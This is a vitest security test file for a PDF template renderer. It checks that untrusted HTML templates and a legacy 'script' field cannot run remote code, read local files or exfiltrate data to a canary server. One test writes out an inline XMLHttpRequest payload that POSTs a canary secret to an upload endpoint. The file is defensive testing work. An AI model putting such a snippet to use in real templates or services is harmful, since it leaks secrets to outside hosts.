import { afterAll, beforeAll, describe, expect, it } from 'vitest'
import { mkdir, writeFile } from 'node:fs/promises'
import { join } from 'node:path'
import { getDocument } from 'pdfjs-dist/legacy/build/pdf.mjs'
import type { PrintTemplateData } from '@worm-print-platform/core'
import { createCanaryCases } from '../../../scripts/security-canary/payloads.mjs'
import { validateCanaryConfig } from '../../../scripts/security-canary/config.mjs'
import { BrowserPool } from '../src/browser-pool.js'
import { renderPdf } from '../src/pdf-render.js'

const { origin, secret, fileUrl, runId, resultDir } = validateCanaryConfig(process.env)

const cases = createCanaryCases({ origin, secret, fileUrl, runId })
let fileReadControl = false
let postControl = false
const reports = new Map<string, {
  expected: string
  observed: string
  attackExecuted: boolean | null
  fileRead: boolean | null
  events: unknown[]
  error?: string
}>()

function templateWithHtml(html: string): PrintTemplateData {
  return {
    paperSize: 'A4',
    orientation: 'portrait',
    margins: { top: 10, right: 10, bottom: 10, left: 10 },
    header: { height: 0, elements: [] },
    footer: { height: 0, elements: [] },
    elements: [{
      id: 'canary-html',
      type: 'html',
      options: { left: 10, top: 10, width: 190, height: 30, testData: html },
    }],
  } as unknown as PrintTemplateData
}

async function readEvents(): Promise<Array<{ caseId: string; kind: string; path: string }>> {
  const response = await fetch(`${origin}/${runId}/events`)
  if (!response.ok) throw new Error(`canary 事件查询失败: ${response.status}`)
  return response.json()
}

async function pdfText(pdf: Uint8Array): Promise<string> {
  const task = getDocument({ data: new Uint8Array(pdf), useSystemFonts: false })
  try {
    const doc = await task.promise
    let text = ''
    for (let pageNumber = 1; pageNumber <= doc.numPages; pageNumber++) {
      const page = await doc.getPage(pageNumber)
      const content = await page.getTextContent()
      text += content.items.map(item => 'str' in item ? item.str : '').join('')
    }
    return text
  } finally {
    await task.destroy()
  }
}

async function runHtmlCase(item: (typeof cases)[number]) {
  let pdf: Uint8Array | undefined
  let error: string | undefined
  try {
    pdf = await renderPdf({ templateJson: templateWithHtml(item.html), printData: {} })
  } catch (caught) {
    error = caught instanceof Error ? caught.message : String(caught)
  }

  const events = (await readEvents()).filter(event => event.caseId === item.id)
  const text = pdf && item.id !== 'image-get' ? await pdfText(pdf) : ''
  const attackExecuted = item.id === 'image-get'
    ? null
    : text.includes('ATTACK_EXECUTED') || text.includes('REMOTE_EXECUTED')
  const fileRead = item.id === 'file-read' ? text.includes('FILE_READ') : null
  const observed = fileRead === true || events.length > 0 ? 'allowed' : 'blocked'
  reports.set(item.id, { expected: item.expected, observed, attackExecuted, fileRead, events, error })
  return { observed, attackExecuted, fileRead, events, error }
}

beforeAll(async () => {
  await mkdir(resultDir, { recursive: true })
  const pool = BrowserPool.getInstance()
  const page = await pool.acquire()
  try {
    await page.goto(fileUrl)
    fileReadControl = (await page.textContent('body') ?? '').includes(secret)
    await page.goto(`${origin}/${runId}/events`)
    await page.evaluate(url => {
      const xhr = new XMLHttpRequest()
      xhr.open('POST', url, false)
      xhr.send('post-control')
    }, `${origin}/${runId}/upload/xhr-post-control`)
    postControl = (await readEvents()).some(event => event.caseId === 'xhr-post-control')
  } finally {
    await pool.release(page)
  }
}, 180_000)

afterAll(async () => {
  await BrowserPool.getInstance().shutdown()
  await writeFile(join(resultDir, 'render.json'), JSON.stringify({
    target: 'render',
    runId,
    controls: { fileRead: fileReadControl, post: postControl },
    cases: [...reports.entries()].map(([id, report]) => ({ id, ...report })),
  }, null, 2))
})

describe('服务端不可信模板 canary', () => {
  it('file-read-control：验证 canary 文件可被浏览器直接读取', () => {
    expect(fileReadControl).toBe(true)
  })

  it('xhr-post-control：可信宿主同源 POST 通道可用', () => {
    expect(postControl).toBe(true)
  })

  for (const item of cases) {
    it(`${item.id}：${item.expected === 'blocked' ? '阻断远程脚本与数据外传' : '保留远程图片资源能力'}`, async () => {
      const result = await runHtmlCase(item)
      expect(result.error).toBeUndefined()
      if (item.expected === 'allowed') {
        expect(result.attackExecuted === null || result.attackExecuted).toBe(true)
        expect(result.observed).toBe('allowed')
        return
      }
      expect(result.attackExecuted).toBe(false)
      if (item.id === 'file-read') {
        expect(fileReadControl).toBe(true)
        expect(result.fileRead).toBe(false)
      }
      expect(result.events).toEqual([])
    }, 120_000)
  }

  it('element-script：旧 script 字段被忽略且不执行', async () => {
    let pdf: Uint8Array | undefined
    let error: string | undefined
    try {
      pdf = await renderPdf({
        templateJson: {
          paperSize: 'A4',
          orientation: 'portrait',
          margins: { top: 10, right: 10, bottom: 10, left: 10 },
          header: { height: 0, elements: [] },
          footer: { height: 0, elements: [] },
          elements: [{
            id: 'element-script',
            type: 'text',
            options: {
              left: 10,
              top: 10,
              width: 100,
              height: 20,
              formatter: 'ELEMENT_SCRIPT_MARKER',
              script: `try {
  const xhr = new XMLHttpRequest()
  xhr.open('POST', ${JSON.stringify(`${origin}/${runId}/upload/element-script`)}, false)
  xhr.send(${JSON.stringify(secret)})
} catch {}
return { visible: false }`,
            },
          }],
        } as unknown as PrintTemplateData,
        printData: {},
      })
    } catch (caught) {
      error = caught instanceof Error ? caught.message : String(caught)
    }

    const events = (await readEvents()).filter(event => event.caseId === 'element-script')
    const attackExecuted = pdf ? !(await pdfText(pdf)).includes('ELEMENT_SCRIPT_MARKER') : false
    reports.set('element-script', {
      expected: 'blocked',
      observed: events.length > 0 ? 'allowed' : 'blocked',
      attackExecuted,
      fileRead: null,
      events,
      error,
    })
    expect(error).toBeUndefined()
    expect(attackExecuted).toBe(false)
    expect(events).toEqual([])
  }, 120_000)
})
